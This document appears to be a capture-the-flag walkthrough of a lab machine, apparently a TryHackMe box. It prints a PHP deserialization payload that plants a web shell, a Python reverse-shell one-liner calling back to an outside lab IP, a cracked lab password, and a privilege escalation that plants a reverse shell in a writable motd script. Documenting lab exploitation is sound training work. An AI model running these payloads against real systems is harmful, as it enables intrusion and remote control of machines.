#php-deserialization

First start enumeration with nmap 

`nmap -sC -sV -oN normal.tcp <IP>`

```
# Nmap 7.93 scan initiated Fri Jan 13 12:10:40 2023 as: nmap -sC -sV -oN normal.tcp -p 22,80 -Pn 10.10.63.153
Nmap scan report for 10.10.63.153
Host is up (0.15s latency).

PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 7.2p2 Ubuntu 4ubuntu2.10 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   2048 44ee1eba072a5469ff11e349d7dba901 (RSA)
|   256 8b2a8fd8409533d5fa7a406a7f29e403 (ECDSA)
|_  256 6559e4402ac2d70577b3af60dacdfc67 (ED25519)
80/tcp open  http    Apache httpd 2.4.18 ((Ubuntu))
|_http-server-header: Apache/2.4.18 (Ubuntu)
|_http-title: Apache2 Ubuntu Default Page: It works
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
# Nmap done at Fri Jan 13 12:11:03 2023 -- 1 IP address (1 host up) scanned in 23.83 seconds
```

as we can see there is a web server running on port 80, let's check it out.

![[Pasted image 20230113121451.png]]
opening in on a browser directed us to a `apache` server default page. let's bruteforce dirs with ffuf.

```
┌──(n16hth4wk㉿n16hth4wk-sec)-[~/Documents/Degub]
└─$ ffuf -u "http://10.10.63.153/FUZZ" -w /usr/share/seclists/Discovery/Web-Content/common.txt -fc 403 -fs 0 -e .txt,.php,.bak,.zip

        /'___\  /'___\           /'___\       
       /\ \__/ /\ \__/  __  __  /\ \__/       
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\      
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/      
         \ \_\   \ \_\  \ \____/  \ \_\       
          \/_/    \/_/   \/___/    \/_/       

       v1.5.0 Kali Exclusive <3
________________________________________________

 :: Method           : GET
 :: URL              : http://10.10.63.153/FUZZ
 :: Wordlist         : FUZZ: /usr/share/seclists/Discovery/Web-Content/common.txt
 :: Extensions       : .txt .php .bak .zip 
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 40
 :: Matcher          : Response status: 200,204,301,302,307,401,403,405,500
 :: Filter           : Response status: 403
 :: Filter           : Response size: 0
________________________________________________

backup                  [Status: 301, Size: 313, Words: 20, Lines: 10, Duration: 153ms]
grid                    [Status: 301, Size: 311, Words: 20, Lines: 10, Duration: 151ms]
index.php               [Status: 200, Size: 5732, Words: 1428, Lines: 204, Duration: 225ms]
index.html              [Status: 200, Size: 11321, Words: 3503, Lines: 376, Duration: 159ms]
javascript              [Status: 301, Size: 317, Words: 20, Lines: 10, Duration: 196ms]
javascripts             [Status: 301, Size: 318, Words: 20, Lines: 10, Duration: 204ms]
message.txt             [Status: 200, Size: 141, Words: 37, Lines: 4, Duration: 165ms]
:: Progress: [23565/23565] :: Job [1/1] :: 247 req/sec :: Duration: [0:01:51] :: Errors: 0 ::
```

now we got hidden dirs, lets start  with the `backup` dir first.

![[Pasted image 20230113123252.png]]
cool we got some backup file, let's download the `index.php.bak` file.

![[Pasted image 20230113125043.png]]
cool this looks like a php deserialization vuln, let's exploit this vuln. let write a php code to generate a serialized object that will create a php reverse shell file as bellow :

```
<?php
class FormSubmit
{
   public $form_file = 'shell.php';
   public $message = '<?php system($_GET[cmd]); ?>';
}
$obj = new FormSubmit;
echo serialize($obj);
?>
```

payload:

```
O:10:"FormSubmit":2:{s:9:"form_file";s:9:"shell.php";s:7:"message";s:28:"<?php system($_GET[cmd]); ?>";}
```

convert to urlencode:

```
O%3A10%3A"FormSubmit"%3A2%3A{s%3A9%3A"form_file"%3Bs%3A9%3A"shell.php"%3Bs%3A7%3A"message"%3Bs%3A28%3A"<%3Fphp system(%24_GET[cmd])%3B %3F>"%3B}
```

Now let's navigate to the `index.php` dir. 

![[Pasted image 20230113210748.png]]

cool let's inject our payload in the `?debug` parameter. remember in the `index.php.bak` the message was `GET_$[debug]`. now let put our payload.

![[Pasted image 20230113211019.png]]

now let's navigate to the `shell.php` dir.

![[Pasted image 20230113211206.png]]
Boom!!! got an RCE, let's get a reverse shell. fire up ncat listener, reverse shell payload:

```
python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.8.49.111",1337));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);import pty; pty.spawn("sh")'
```

![[Pasted image 20230113211543.png]]
got a reverse shell.

## Privilege Escalation

![[Pasted image 20230113212318.png]]
found an `.htpasswd` file, saw some creds in it, let's try cracking the password hash. 
`james:$apr1$zPZMix2A$d8fBXH0em33bfI9UTt9Nq1` cracked to `james:jamaica`. let's su with the creds.

![[Pasted image 20230113213029.png]]
found a note in james dir. let's check the content of th note

```
james@osboxes:~$ cat Note-To-James.txt 
Dear James,

As you may already know, we are soon planning to submit this machine to THM's CyberSecurity Platform! Crazy... Isn't it? 

But there's still one thing I'd like you to do, before the submission.

Could you please make our ssh welcome message a bit more pretty... you know... something beautiful :D

I gave you access to modify all these files :) 

Oh and one last thing... You gotta hurry up! We don't have much time left until the submission!

Best Regards,

root
james@osboxes:~$ 
```

the note above stated by root says the user `james` has writ perm to some files that interacts with ssh. let's check for writable file in this target.

```
james@osboxes:~$ find /etc -type f -writable 2>/dev/null
/etc/update-motd.d/10-help-text
/etc/update-motd.d/91-release-upgrade
/etc/update-motd.d/98-fsck-at-reboot
/etc/update-motd.d/98-reboot-required
/etc/update-motd.d/00-header
/etc/update-motd.d/00-header.save
/etc/update-motd.d/99-esm
/etc/update-motd.d/90-updates-available
james@osboxes:~$ 
```

as we can see those are the file in which user james has write perm to. now let's edit the `/etc/update-motd.d/00-header` file. 

![[Pasted image 20230113215420.png]]
let's add a revshell or create an suid at the buttom of the file.

![[Pasted image 20230113215658.png]]

now let's ssh to trigger the rev shell.

![[Pasted image 20230113215816.png]]

Boom got shell as user root.

